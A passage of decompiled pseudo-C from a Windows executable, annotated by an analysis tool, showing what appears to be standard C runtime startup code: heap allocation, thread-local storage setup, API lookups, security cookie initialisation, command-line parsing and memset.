  if (a1 != 0) {
    v1 = sub_401b1c();
    sub_401b61(1, v1 + 32);
    v2 = sub_401b1c();
    v3 = sub_401c29(v2 + 32);
    sub_401b1c();
    v4 = sub_401d57();
    v5 = sub_401b1c();
    sub_401bf8(v3, v5 + 32);
    sub_401518();
    return v4;
  }
  v6 = sub_40181c();
  *(int *)v6 = 22;
  sub_401a47();
  return -1;
}


int __cdecl sub_401518(void)
{
  int v1;

  v1 = sub_401b1c();
  return sub_401bcb(1, v1 + 32);
}

// 0x16a6 not written: a function that opens the stack and does not come back after its call


int __cdecl sub_40181c(void)
{
  int v1;

  v1 = sub_402ebb();
  if (v1 != 0) {
    return v1 + 8;
  }
  return (int)&byte_412170;
}


int __cdecl sub_401870(unsigned int a1, unsigned int a2, int a3)
{
  unsigned int v1;
  int v2;
  int v3;

  if (a1 == 0 || a2 <= 0xffffffe0U / a1) {
    v1 = a1 * a2;
    if (v1 == 0) {
      // never ran
      v1 = 1;
    }
    while (true) {
      if (v1 > 0xffffffe0U) {
        v2 = 0;
      }
      else {
        v2 = HeapAlloc(dword_413454, 8, v1);
        if (v2 != 0) {
          return v2;
        }
      }
      if (dword_413c98 == 0) {
        break;
      }
      v3 = sub_4040e2(v1);
      if (v3 == 0) {
        // never ran
        if (a3 == 0) {
          return 0;
        }
        *(int *)a3 = 12;
        return 0;
      }
    }
    if (a3 != 0) {
      // never ran
      *(int *)a3 = 12;
    }
    return v2;
  }
  a3 = sub_40181c();
  *(int *)a3 = 12;
  return 0;
}


int __cdecl sub_401a0f(int a1)
{

  dword_413410 = a1;
  return a1;
}


int __cdecl sub_401b1c(void)
{

  return (int)&off_412178;
}


int __cdecl sub_401b61(int a1, int a2)
{

  if (a1 > 19) {
    // never ran
    return EnterCriticalSection(a2 + 32);
  }
  sub_4043e4(a1 + 16);
  *(int *)(a2 + 12) |= 32768;
  return a2;
}


int __cdecl sub_401bcb(int a1, int a2)
{

  if (a1 > 19) {
    // never ran
    return LeaveCriticalSection(a2 + 32);
  }
  *(int *)(a2 + 12) &= 0xffff7fffU;
  return sub_40454e(a1 + 16);
}


void __cdecl sub_401bf8(int a1, int a2)
{

  if (a1 == 0) {
    return;
  }
  if ((*(int *)(a2 + 12) & 0x1000) != 0) {
    // never ran
    sub_404293(a2);
    *(int *)(a2 + 12) &= 0xffffeeffU;
    *(int *)(a2 + 24) = 0;
    *(int *)a2 = 0;
    *(int *)(a2 + 8) = 0;
  }
  return;
}


int __cdecl sub_401c29(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  v1 = sub_404674(a1);
  v2 = sub_404698(v1);
  if (v2 == 0) {
    return v2;
  }
  v3 = sub_401b1c();
  if (a1 != v3 + 32) {
    // never ran
    v4 = sub_401b1c();
    if (a1 != v4 + 64) {
      v5 = 0;
      return v5;
    }
    v6 = 1;
  }
  else {
    // never ran
    v6 = 0;
  }
  dword_413414++;
  if ((*(int *)(a1 + 12) & 0x10c) == 0) {
    // never ran
    if (*(int *)(v6 * 4 + (int)&dword_413418) == 0) {
      v7 = sub_4045e3(4096);
      *(int *)(v6 * 4 + (int)&dword_413418) = v7;
      if (v7 == 0) {
        v8 = a1 + 20;
        *(int *)(a1 + 8) = v8;
        *(int *)a1 = v8;
        *(int *)(a1 + 24) = 2;
        *(int *)(a1 + 4) = 2;
        goto LABEL_401cbc;
      }
    }
    v9 = *(int *)(v6 * 4 + (int)&dword_413418);
    *(int *)(a1 + 8) = v9;
    *(int *)a1 = v9;
    *(int *)(a1 + 24) = 4096;
    *(int *)(a1 + 4) = 4096;
LABEL_401cbc:
    *(int *)(a1 + 12) |= 4354;
    v5 = 1;
    return v5;
  }
  v5 = 0;
  return v5;
}


int __fastcall sub_401ccf(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;

  *(_BYTE *)(a1 + 12) = 0;
  if (a3 != 0) {
    *(int *)a1 = *(int *)a3;
    *(int *)(a1 + 4) = *(int *)(a3 + 4);
    return a1;
  }
  v1 = sub_402ea3();
  *(int *)(a1 + 8) = v1;
  v2 = *(int *)(v1 + 108);
  *(int *)a1 = v2;
  *(int *)(a1 + 4) = *(int *)(v1 + 104);
  if (v2 != dword_412bfc && (*(int *)(v1 + 112) & dword_412cb8) == 0) {
    // never ran
    v3 = sub_40497b();
    *(int *)a1 = v3;
  }
  if (*(int *)(a1 + 4) != dword_41299c && (*(int *)(*(int *)(a1 + 8) + 112) & dword_412cb8) == 0) {
    // never ran
    v4 = sub_404cfd();
    *(int *)(a1 + 4) = v4;
  }
  v5 = *(int *)(a1 + 8);
  v6 = *(_DWORD *)(v5 + 112);
  if ((v6 & 2) != 0) {
    return a1;
  }
  *(int *)(v5 + 112) = v6 | 2;
  *(_BYTE *)(a1 + 12) = 1;
  return a1;
}

// 0x1d57 not written: a value nobody can tell (a register left by a call)


int __cdecl sub_4028d7(char a1, int a2, int a3)
{
  int v1;
  int v2;

  if ((unsigned __int8)(*(_BYTE *)(a2 + 12) & 0x40) == 0 || *(int *)(a2 + 8) != 0) {
    v1 = *(int *)(a2 + 4) - 1;
    *(int *)(a2 + 4) = v1;
    if (v1 < 0) {
      v2 = sub_40521b((int)a1, a2);
      if (v2 == -1) {
        // never ran
        *(int *)a3 = -1;
        return a3;
      }
    }
    else {
      *(char *)*(int *)a2 = a1;
      (*(int *)a2)++;
    }
  }
  (*(int *)a3)++;
  return a3;
}


void __cdecl sub_40291f(int a1, int a2, int a3, int a4)
{

  if (a2 < 1) {
    return;
  }
  while (a2 > 0) {
    // never ran
    sub_4028d7(a1, a3, a4);
    a2--;
    if (*(int *)a4 == -1) {
      break;
    }
  }
  return;
}


int __cdecl sub_40294b(int a1, int a2, int a3, int a4, int a5)
{
  int v1;

  v1 = *(int *)a5;
  if ((unsigned __int8)(*(_BYTE *)(a3 + 12) & 0x40) == 0 || *(int *)(a3 + 8) != 0) {
    *(int *)a5 = 0;
    if (a2 >= 1) {
      while (a2 > 0) {
        sub_4028d7((unsigned int)*(_BYTE *)a1, a3, a4);
        if (*(int *)a4 == -1) {
          // never ran
          if (*(int *)a5 != 42) {
            break;
          }
          sub_4028d7(63, a3, a4);
        }
        a1++;
        a2--;
      }
      if (*(int *)a5 != 0) {
        return a4;
      }
    }
    *(int *)a5 = v1;
    a4 = v1;
    return a4;
  }
  *(int *)a4 += a2;
  return a2;
}


void __cdecl sub_4029d0(_QWORD a1, int a2)
{
  int v1;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_0;
  _BYTE auStack_res8 [4];

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = (int)(unsigned int)_alloca((unsigned int)a2 + 240);
  *(int *)(v1 + 108) = unaff_RBX;
  *(int *)(v1 + 104) = unaff_RSI;
  *(int *)(v1 + 100) = unaff_RDI;
  *(int *)(v1 + 96) = dword_412000 ^ (int)auStack_res8;
  *(int *)(v1 + 92) = in_stack_0;
  UNRECOVERED(in_stack_0);
}


void __cdecl sub_402a15(void)
{
  int unaff_RBP;
  int in_stack_0;

  // right only while nothing it calls raises an exception: what it does then is not written
  *(int *)unaff_RBP = in_stack_0;
  UNRECOVERED(in_stack_0);
}


int __cdecl sub_402ea3(void)
{
  int v1;

  v1 = sub_402ebb();
  if (v1 != 0) {
    return v1;
  }
  sub_4030bc(16);
  return v1;
}


int __cdecl sub_402ebb(void)
{
  int v1;
  int v2;
  int v3;
  int thread_id;

  v1 = GetLastError();
  v2 = sub_403d61(dword_412400);
  if (v2 == 0) {
    // never ran
    v2 = sub_40459b(1, 956);
    if (v2 != 0) {
      v3 = sub_403d80(dword_412400, v2);
      if (v3 == 0) {
        sub_404563(v2);
        v2 = 0;
      }
      else {
        sub_402f2a(v2, 0);
        thread_id = GetCurrentThreadId();
        *(int *)(v2 + 4) = -1;
        *(int *)v2 = thread_id;
      }
    }
  }
  SetLastError(v1);
  return v2;
}


int __cdecl sub_402f2a(int a1, int a2)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  *(int *)(a1 + 92) = (int)&byte_40d1d8;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 20) = 1;
  *(int *)(a1 + 112) = 1;
  *(_WORD *)(a1 + 184) = 67;
  *(_WORD *)(a1 + 446) = 67;
  *(int *)(a1 + 104) = (int)&byte_412778;
  *(int *)(a1 + 952) = 0;
  sub_4043e4(13);
  v1 = *(int *)(a1 + 104);
  _InterlockedExchangeAdd((int *)v1, 1);
  sub_402fcb();
  sub_4043e4(12);
  *(int *)(a1 + 108) = a2;
  if (a2 == 0) {
    *(int *)(a1 + 108) = dword_412bfc;
  }
  sub_4046ec(*(int *)(a1 + 108));
  return sub_402fd4();
}


int __cdecl sub_402fcb(void)
{

  return sub_40454e(13);
}


int __cdecl sub_402fd4(void)
{

  return sub_40454e(12);
}


int __cdecl sub_402fdf(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int thread_id;

  sub_40318e();
  v1 = sub_404515();
  if (v1 != 0) {
    v2 = sub_403d24(sub_402d6e);
    dword_412400 = v2;
    if (v2 != -1) {
      v3 = sub_40459b(1, 956);
      if (v3 != 0) {
        v4 = sub_403d80(dword_412400, v3);
        if (v4 != 0) {
          sub_402f2a(v3, 0);
          thread_id = GetCurrentThreadId();
          *(int *)(v3 + 4) = -1;
          *(int *)v3 = thread_id;
          return 1;
        }
      }
      sub_403055();
      return 0;
    }
  }
  sub_403055();
  return 0;
}

// 0x3072 not written: a call through an address, and nothing says who removes its parameters (at 0x30a0)


void __cdecl sub_4030a6(int a1)
{

  sub_403072();
  ExitProcess(a1);
}

// 0x30f6 not written: a call to a function that is not read: 35284


int __cdecl sub_40318e(void)
{
  int v1;
  int module;
  unsigned int procedure_address;
  unsigned int procedure_address2;
  unsigned int procedure_address3;
  unsigned int procedure_address4;
  unsigned int procedure_address5;
  unsigned int procedure_address6;
  unsigned int procedure_address7;
  unsigned int procedure_address8;
  unsigned int procedure_address9;
  unsigned int procedure_address10;
  unsigned int procedure_address11;
  unsigned int procedure_address12;
  unsigned int procedure_address13;
  unsigned int procedure_address14;
  unsigned int procedure_address15;
  unsigned int procedure_address16;
  unsigned int procedure_address17;
  unsigned int procedure_address18;
  unsigned int procedure_address19;
  unsigned int procedure_address20;
  unsigned int procedure_address21;
  unsigned int procedure_address22;
  unsigned int procedure_address23;
  unsigned int procedure_address24;
  unsigned int procedure_address25;
  unsigned int procedure_address26;
  unsigned int procedure_address27;
  unsigned int procedure_address28;
  unsigned int procedure_address29;
  unsigned int procedure_address30;
  unsigned int procedure_address31;
  unsigned int procedure_address32;
  unsigned int procedure_address33;
  int v36;

  v1 = EncodePointer(0);
  sub_404108(v1);
  sub_401a0f(v1);
  sub_405997(v1);
  sub_4059b1(v1);
  sub_405846();
  sub_405bc2(v1);
  module = GetModuleHandleW(&byte_40dd04);
  procedure_address = GetProcAddress(module,"FlsAlloc");
  dword_413e80 = procedure_address ^ dword_412000;
  procedure_address2 = GetProcAddress(module,"FlsFree");
  dword_413e84 = procedure_address2 ^ dword_412000;
  procedure_address3 = GetProcAddress(module,"FlsGetValue");
  dword_413e88 = procedure_address3 ^ dword_412000;
  procedure_address4 = GetProcAddress(module,"FlsSetValue");
  dword_413e8c = procedure_address4 ^ dword_412000;
  procedure_address5 = GetProcAddress(module,"InitializeCriticalSectionEx");
  dword_413e90 = procedure_address5 ^ dword_412000;
  procedure_address6 = GetProcAddress(module,"CreateEventExW");
  dword_413e94 = procedure_address6 ^ dword_412000;
  procedure_address7 = GetProcAddress(module,"CreateSemaphoreExW");
  dword_413e98 = procedure_address7 ^ dword_412000;
  procedure_address8 = GetProcAddress(module,"SetThreadStackGuarantee");
  dword_413e9c = procedure_address8 ^ dword_412000;
  procedure_address9 = GetProcAddress(module,"CreateThreadpoolTimer");
  dword_413ea0 = procedure_address9 ^ dword_412000;
  procedure_address10 = GetProcAddress(module,"SetThreadpoolTimer");
  dword_413ea4 = procedure_address10 ^ dword_412000;
  procedure_address11 = GetProcAddress(module,"WaitForThreadpoolTimerCallbacks");
  dword_413ea8 = procedure_address11 ^ dword_412000;
  procedure_address12 = GetProcAddress(module,"CloseThreadpoolTimer");
  dword_413eac = procedure_address12 ^ dword_412000;
  procedure_address13 = GetProcAddress(module,"CreateThreadpoolWait");
  dword_413eb0 = procedure_address13 ^ dword_412000;
  procedure_address14 = GetProcAddress(module,"SetThreadpoolWait");
  dword_413eb4 = procedure_address14 ^ dword_412000;
  procedure_address15 = GetProcAddress(module,"CloseThreadpoolWait");
  dword_413eb8 = procedure_address15 ^ dword_412000;
  procedure_address16 = GetProcAddress(module,"FlushProcessWriteBuffers");
  dword_413ebc = procedure_address16 ^ dword_412000;
  procedure_address17 = GetProcAddress(module,"FreeLibraryWhenCallbackReturns");
  dword_413ec0 = procedure_address17 ^ dword_412000;
  procedure_address18 = GetProcAddress(module,"GetCurrentProcessorNumber");
  dword_413ec4 = procedure_address18 ^ dword_412000;
  procedure_address19 = GetProcAddress(module,"GetLogicalProcessorInformation");
  dword_413ec8 = procedure_address19 ^ dword_412000;
  procedure_address20 = GetProcAddress(module,"CreateSymbolicLinkW");
  dword_413ecc = procedure_address20 ^ dword_412000;
  procedure_address21 = GetProcAddress(module,"SetDefaultDllDirectories");
  dword_413ed0 = procedure_address21 ^ dword_412000;
  procedure_address22 = GetProcAddress(module,"EnumSystemLocalesEx");
  dword_413ed8 = procedure_address22 ^ dword_412000;
  procedure_address23 = GetProcAddress(module,"CompareStringEx");
  dword_413ed4 = procedure_address23 ^ dword_412000;
  procedure_address24 = GetProcAddress(module,"GetDateFormatEx");
  dword_413edc = procedure_address24 ^ dword_412000;
  procedure_address25 = GetProcAddress(module,"GetLocaleInfoEx");
  dword_413ee0 = procedure_address25 ^ dword_412000;
  procedure_address26 = GetProcAddress(module,"GetTimeFormatEx");
  dword_413ee4 = procedure_address26 ^ dword_412000;
  procedure_address27 = GetProcAddress(module,"GetUserDefaultLocaleName");
  dword_413ee8 = procedure_address27 ^ dword_412000;
  procedure_address28 = GetProcAddress(module,"IsValidLocaleName");
  dword_413eec = procedure_address28 ^ dword_412000;
  procedure_address29 = GetProcAddress(module,"LCMapStringEx");
  dword_413ef0 = procedure_address29 ^ dword_412000;
  procedure_address30 = GetProcAddress(module,"GetCurrentPackageId");
  dword_413ef4 = procedure_address30 ^ dword_412000;
  procedure_address31 = GetProcAddress(module,"GetTickCount64");
  dword_413ef8 = procedure_address31 ^ dword_412000;
  procedure_address32 = GetProcAddress(module,"GetFileInformationByHandleExW");
  dword_413efc = procedure_address32 ^ dword_412000;
  procedure_address33 = GetProcAddress(module,"SetFileInformationByHandleW");
  v36 = (int)procedure_address33 ^ dword_412000;
  dword_413f00 = v36;
  return v36;
}


int __cdecl sub_4031c6(unsigned int a1, unsigned int a2)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;

  v1 = a2 - a1 + 3 >> 2;
  v2 = (unsigned int)(a2 < a1) - 1 & v1;
  if (v2 == 0) {
    return v1;
  }
  v3 = 0;
  do {
    v4 = *(int *)(a1 + v3 * 4);
    if (v4 != 0) {
      v4 = (int)(*(code *)*(int *)(a1 + v3 * 4))();
    }
    v3++;
  } while (v3 < v2);
  return v4;
}


int __cdecl sub_4031fc(unsigned int a1, unsigned int a2)
{
  int v1;
  int v2;

  v1 = 0;
  while (a1 < a2 && v1 == 0) {
    v2 = *(int *)a1;
    if (v2 != 0) {
      v1 = (int)(*(code *)v2)();
    }
    a1 += 4;
  }
  return v1;
}


int __cdecl sub_40321e(void)
{

  return sub_4043e4(8);
}


int __cdecl sub_403227(void)
{

  return sub_40454e(8);
}

// 0x3230 not written: a function that opens the stack and does not come back after its call


void __cdecl sub_40334a(int a1)
{

  if (*(int *)(a1 + 16) == 0) {
    return;
  }
  sub_40454e(8);
  return;
}


int __cdecl sub_40335f(void)
{

  return sub_403230();
}


int __cdecl sub_403373(void)
{
  int heap;

  heap = GetProcessHeap();
  dword_413454 = heap;
  return heap != 0;
}

// 0x3388 not written: a function that opens the stack and does not come back after its call


int __cdecl sub_403633(void)
{

  return sub_40454e(11);
}


int __fastcall sub_40363c(int a1)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int var_C;
  int var_8;

  var_8 = a1;
  var_C = a1;
  if (dword_413f18 == 0) {
    sub_404a46();
  }
  byte_41365c = 0;
  GetModuleFileNameA(0,&byte_413558, 260);
  v1 = dword_414f48;
  dword_413438 = (int)&byte_413558;
  if (v1 == 0 || *(_BYTE *)v1 == 0) {
    // never ran
    v1 = (int)&byte_413558;
  }
  sub_4036ef(v1, 0, 0,&var_8,&var_C);
  v2 = (unsigned int)var_8;
  if (v2 <= 0x3ffffffe) {
    v3 = (unsigned int)var_C;
    if (v3 <= 0xfffffffeU) {
      v4 = v3 + v2 * 4;
      if (v4 >= v3) {
        v5 = sub_4045e3(v4);
        if (v5 != 0) {
          sub_4036ef(v1, v5, v5 + v2 * 4,&var_8,&var_C);
          dword_413428 = v5;
          dword_413424 = var_8 - 1;
          return 0;
        }
      }
    }
  }
  return -1;
}


int __cdecl sub_4036ef(int a1, int a2, int a3, int a4, int a5)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  unsigned int v6;
  unsigned __int8 v7;
  int v8;
  char v9;
  int v10;

  *(int *)a5 = 0;
  *(int *)a4 = 1;
  if (a2 != 0) {
    *(int *)a2 = a3;
    a2 += 4;
  }
  v1 = 0;
  while (true) {
    if (*(_BYTE *)a1 != '"') {
      (*(int *)a5)++;
      if (a3 != 0) {
        *(_BYTE *)a3 = *(_BYTE *)a1;
        a3++;
      }
      v2 = *(_BYTE *)a1;
      v3 = a1 + 1;
      v4 = sub_405c29((unsigned int)v2);
      if (v4 != 0) {
        // never ran
        (*(int *)a5)++;
        if (a3 != 0) {
          *(_BYTE *)a3 = *(_BYTE *)v3;
          a3++;
        }
        v3 = a1 + 2;
      }
      if (v2 == 0) {
        a1 = v3 - 1;
        goto LABEL_403780;
      }
      a1 = v3;
    }
    else {
      a1++;
      v1 = v1 == 0;
      v2 = 34;
    }
    if (v1 == 0) {
      v1 = 0;
      if (v2 == ' ' || v2 == 9) {
        break;
      }
    }
  }
  if (a3 != 0) {
    // never ran
    *(_BYTE *)(a3 - 1) = 0;
  }
LABEL_403780:
  v5 = 0;
  while (*(_BYTE *)a1 != 0) {
    // never ran
    while (*(_BYTE *)a1 == ' ' || *(_BYTE *)a1 == 9) {
      a1++;
    }
    if (*(_BYTE *)a1 == 0) {
      break;
    }
    if (a2 != 0) {
      *(int *)a2 = a3;
      a2 += 4;
    }
    (*(int *)a4)++;
    while (true) {
      for (v6 = 0; *(_BYTE *)(a1 + v6) == '\\'; v6++) {
      }
      a1 += (int)v6;
      if (*(_BYTE *)a1 != '"') {
        v7 = 1;
      }
      else {
        if ((v6 & 1) != 0) {
          v7 = 1;
        }
        else {
          if (v5 != 0) {
            v8 = a1 + 1;
            if (*(_BYTE *)v8 == '"') {
              a1 = v8;
              v7 = 1;
              goto LABEL_4037ee;
            }
          }
          v5 = v5 == 0;
          v7 = 0;
        }
LABEL_4037ee:
        v6 >>= 1;
      }
      while (v6 != 0) {
        if (a3 != 0) {
          *(_BYTE *)a3 = '\\';
          a3++;
        }
        (*(int *)a5)++;
        v6--;
      }
      v9 = *(char *)a1;
      if (v9 == 0 || v5 == 0 && (v9 == ' ' || v9 == 9)) {
        break;
      }
      if (v7 != 0) {
        v10 = sub_405c29((int)v9);
        if (a3 == 0) {
          if (v10 != 0) {
            (*(int *)a5)++;
            a1++;
          }
        }
        else {
          if (v10 != 0) {
            *(_BYTE *)a3 = *(_BYTE *)a1;
            (*(int *)a5)++;
            a1++;
            a3++;
          }
          *(_BYTE *)a3 = *(_BYTE *)a1;
          a3++;
        }
        (*(int *)a5)++;
      }
      a1++;
    }
    if (a3 != 0) {
      *(_BYTE *)a3 = 0;
      a3++;
    }
    (*(int *)a5)++;
  }
  if (a2 != 0) {
    *(int *)a2 = 0;
  }
  (*(int *)a4)++;
  return a4;
}


int __cdecl sub_40386b(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  if (dword_413f18 == 0) {
    // never ran
    sub_404a46();
  }
  v1 = dword_4130e4;
  if (v1 != 0) {
    v2 = 0;
    while (*(_BYTE *)v1 != 0) {
      if (*(_BYTE *)v1 != '=') {
        v2++;
      }
      v3 = sub_405190(v1);
      v1 += v3 + 1;
    }
    v4 = sub_40459b(v2 + 1, 4);
    dword_413430 = v4;
    if (v4 != 0) {
      v5 = dword_4130e4;
      if (*(_BYTE *)v5 != 0) {
        while (*(_BYTE *)v5 != 0) {
          v6 = sub_405190(v5);
          v7 = v6 + 1;
          if (*(_BYTE *)v5 != '=') {
            v8 = sub_40459b(v7, 1);
            *(int *)v4 = v8;
            if (v8 == 0) {
              // never ran
              sub_404563(dword_413430);
              dword_413430 = 0;
              v9 = -1;
              return v9;
            }
            v10 = sub_405c3f(v8, v7, v5);
            if (v10 != 0) {
              // never ran
              sub_401a57();
            }
            v4 += 4;
          }
          v5 += v6 + 1;
        }
        v5 = dword_4130e4;
      }
      sub_404563(v5);
      dword_4130e4 = 0;
      *(int *)v4 = 0;
      dword_413f1c = 1;
      v9 = 0;
      return v9;
    }
  }
  return -1;
}


int __cdecl sub_403b66(int a1)
{

  dword_413660 = a1;
  return a1;
}


int __cdecl sub_403bb3(void)
{
  unsigned int v1;
  unsigned int thread_id;
  unsigned int process_id;
  unsigned int v4;
  unsigned int v5;
  int v6;
  int var_18 [2];
  int var_10 [2];
  int var_8;

  var_10[0] = 0;
  var_10[1] = 0;
  v1 = (*(_DWORD *)&dword_412000);
  if (v1 == -0x44bf19b2 || (v1 & 0xffff0000U) == 0) {
    GetSystemTimeAsFileTime(var_10);
    var_8 = var_10[1] ^ var_10[0];
    thread_id = GetCurrentThreadId();
    var_8 ^= thread_id;
    process_id = GetCurrentProcessId();
    var_8 ^= process_id;
    QueryPerformanceCounter(var_18);
    v4 = (unsigned int)var_18[1] ^ (unsigned int)var_18[0] ^ (unsigned int)var_8 ^ (unsigned int)&var_8;
    if (v4 != -0x44bf19b2) {
      // never ran
      if ((v4 & 0xffff0000U) != 0) {
        v5 = (int)&var_8;
      }
      else {
        v5 = (v4 | 0x4711) << 16;
        v4 |= v5;
      }
    }
    else {
      // never ran
      v4 = 0xbb40e64fU;
      v5 = (int)&var_8;
    }
    (*(_DWORD *)&dword_412000) = v4;
    dword_412004 = ~v4;
    return v5;
  }
  v6 = ~(int)v1;
  dword_412004 = v6;
  return v6;
}


void __cdecl sub_403c4f(void)
{
  unsigned int v1;
  int v2;

  for (v1 = (unsigned int)&byte_410f60; v1 < (unsigned int)&byte_410f60; v1 += 4) {
    // never ran
    v2 = *(int *)v1;
    if (v2 != 0) {
      (*(code *)v2)();
    }
  }
  return;
}


int __cdecl sub_403c8f(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int length;

  v1 = GetEnvironmentStringsW();
  if (v1 == 0) {
    return 0;
  }
  v2 = v1;
  if (*(_WORD *)v1 != 0) {
    while (true) {
      v3 = v2 + 2;
      if (*(_WORD *)v3 != 0) {
        v2 = v3;
      }
      else {
        v2 += 4;
        if (*(_WORD *)v2 == 0) {
          break;
        }
      }
    }
  }
  v4 = (v2 - v1 >> 1) + 1;
  v5 = WideCharToMultiByte(0, 0, v1, v4, 0, 0, 0, 0);
  if (v5 != 0) {
    v6 = sub_4045e3(v5);
    if (v6 != 0) {
      length = WideCharToMultiByte(0, 0, v1, v4, v6, v5, 0, 0);
      if (length == 0) {
        // never ran
        sub_404563(v6);
        v6 = 0;
      }
      FreeEnvironmentStringsW(v1);
      return v6;
    }
  }
  FreeEnvironmentStringsW(v1);
  v6 = 0;
  return v6;
}


int __cdecl sub_403d24(int a1)
{
  int v1;

  v1 = dword_413e80 ^ dword_412000;
  if (v1 == 0) {
    // never ran
    return TlsAlloc();
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __cdecl sub_403d61(int a1)
{
  int v1;

  v1 = dword_413e88 ^ dword_412000;
  if (v1 == 0) {
    // never ran
    return TlsGetValue(a1);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __cdecl sub_403d80(int a1, int a2)
{
  int v1;

  v1 = dword_413e8c ^ dword_412000;
  if (v1 == 0) {
    // never ran
    return TlsSetValue(a1, a2);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v1)(0, 0, a1, a2);
}


int __cdecl sub_403da2(int a1, int a2, int a3)
{
  int v1;

  v1 = dword_413e90 ^ dword_412000;
  if (v1 != 0) {
    return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int))v1)(0, 0, a1, a2, a3);
  }
  InitializeCriticalSectionAndSpinCount(a1, a2);
  return 1;
}


int __cdecl sub_40409b(int a1)
{

  return SetUnhandledExceptionFilter(a1);
}


int __cdecl sub_404108(int a1)
{

  dword_413c94 = a1;
  return a1;
}


__int64 __cdecl sub_404120(unsigned int a1, unsigned __int8 a2, unsigned int a3)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  unsigned __int64 v6;
  int v7;
  __int64 v8;
  int v9;
  unsigned int v10;
  unsigned int v11;
  unsigned int v12;
  int v13;
  unsigned int v14;
  unsigned int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;
  unsigned int v19;
  int v20;
  int v21;
  unsigned int count;
  unsigned int index;
  int v24;
  unsigned int v25;
  int v26;
  int v27;
  unsigned int count2;
  unsigned int index2;

  if (a3 == 0) {
    // never ran
    return CONCAT44(a3, a1);
  }
  if ((dword_413e48 & 2) == 0) {
    if ((int)a3 < 128 || (dword_412cf0 & 2) == 0) {
      if (a3 < 4) {
        v1 = a1;
      }
      else {
        v2 = -a1 & 3;
        if (v2 == 0) {
          v1 = a1;
        }
        else {
          // never ran
          v3 = 0;
          while (true) {
            if (v3 >= v2) {
              a3 -= v2;
              v1 = a1 + v3;
              break;
            }
            *(_BYTE *)(a1 + v3) = a2;
            v3++;
          }
        }
        v4 = (int)a3 & 3;
        v5 = (int)(a3 >> 2);
        if (v5 != 0) {
          __stosd(v1,(unsigned int)a2 * 0x1010101, v5);
          if (v4 == 0) {
            return CONCAT44((unsigned int)v4, a1);
          }
          v1 += v5 * 4;
        }
        a3 = v4;
      }
      do {
        *(_BYTE *)v1 = a2;
        a3--;
        v1++;
      } while (a3 != 0);
      return CONCAT44(a3, a1);
    }
    if (a2 != 0) {
      // never ran
      v6 = (unsigned __int64)a2 << 8 | (unsigned __int64)a2;
      v7 = (int)(v6 << 16 | v6);
      v8 = CONCAT44((unsigned int)v7,(unsigned int)v7);
    }
    else {
      // never ran
      v8 = 0;
    }
    v9 = (int)a1 & 0xf;
    if (v9 != 0) {
      // never ran
      v10 = -(unsigned int)v9 + 16;
      v11 = v10 & 3;
      v12 = 0;
      while (true) {
        v13 = (int)a1 + (int)v12;
        if (v12 >= v11) {
          break;
        }
        *(_BYTE *)(a1 + v12) = a2;
        v12++;
      }
      v14 = v10 >> 2;
      v15 = 0;
      while (true) {
        if (v15 >= v14) {
          a3 -= v10;
          v16 = v13 + v15 * 4;
          break;
        }
        *(int *)(v13 + v15 * 4) = (int)v8;
        v15++;
      }
    }
    else {
      v16 = a1;
    }
    v17 = a3 & 0x7f;
    v18 = a3 >> 7;
    v19 = 0;
    while (true) {
      // never ran
      v20 = v16 + (int)v19 * 128;
      if (v19 >= v18) {
        break;
      }
      v21 = v16 + (int)v19 * 128;
      *(__int64 *)v21 = v8;
      *(__int64 *)(v21 + 8) = v8;
      *(__int64 *)(v21 + 16) = v8;
      *(__int64 *)(v21 + 24) = v8;
      *(__int64 *)(v21 + 32) = v8;
      *(__int64 *)(v21 + 40) = v8;
      *(__int64 *)(v21 + 48) = v8;
      *(__int64 *)(v21 + 56) = v8;
      *(__int64 *)(v21 + 64) = v8;
      *(__int64 *)(v21 + 72) = v8;
      *(__int64 *)(v21 + 80) = v8;
      *(__int64 *)(v21 + 88) = v8;
      *(__int64 *)(v21 + 96) = v8;
      *(__int64 *)(v21 + 104) = v8;
      *(__int64 *)(v21 + 112) = v8;
      *(__int64 *)(v21 + 120) = v8;
      v19++;
    }
    if (v17 == 0) {
      // never ran
      return CONCAT44(v17, a1);
    }
    count = v17 >> 4;
    for (index = 0; index < count; index++) {
      // never ran
      v24 = v20 + (int)index * 16;
      *(__int64 *)v24 = v8;
      *(__int64 *)(v24 + 8) = v8;
    }
    v25 = a3 & 0xf;
    if (v25 == 0) {
      // never ran
      return CONCAT44(v25, a1);
    }
    v26 = v20 + index * 16;
    for (v27 = v25 >> 2; v27 != 0; v27--) {
      // never ran
      *(int *)v26 = (int)v8;
      v26 += 4;
    }
    count2 = a3 & 3;
    for (index2 = 0; index2 < count2; index2++) {
      // never ran
      *(_BYTE *)(v26 + index2) = a2;
    }
    return CONCAT44((unsigned int)v27, a1);
  }
  memset(a1,(unsigned int)a2, a3);
  return CONCAT44(a3, a1);
}


int __cdecl sub_40424d(int a1)
{
  int v1;
  int v2;

  if (a1 == 0) {
    return sub_404300(a1);
  }
  v1 = sub_404293(a1);
  if (v1 != 0) {
    return -1;
  }
  if ((*(int *)(a1 + 12) & 0x4000) == 0) {
    return 0;
  }
  v2 = sub_404674(a1);
  return -(unsigned int)(sub_40633d(v2) != 0);
}


int __cdecl sub_404293(int a1)
{
  int v1;
  int v2;
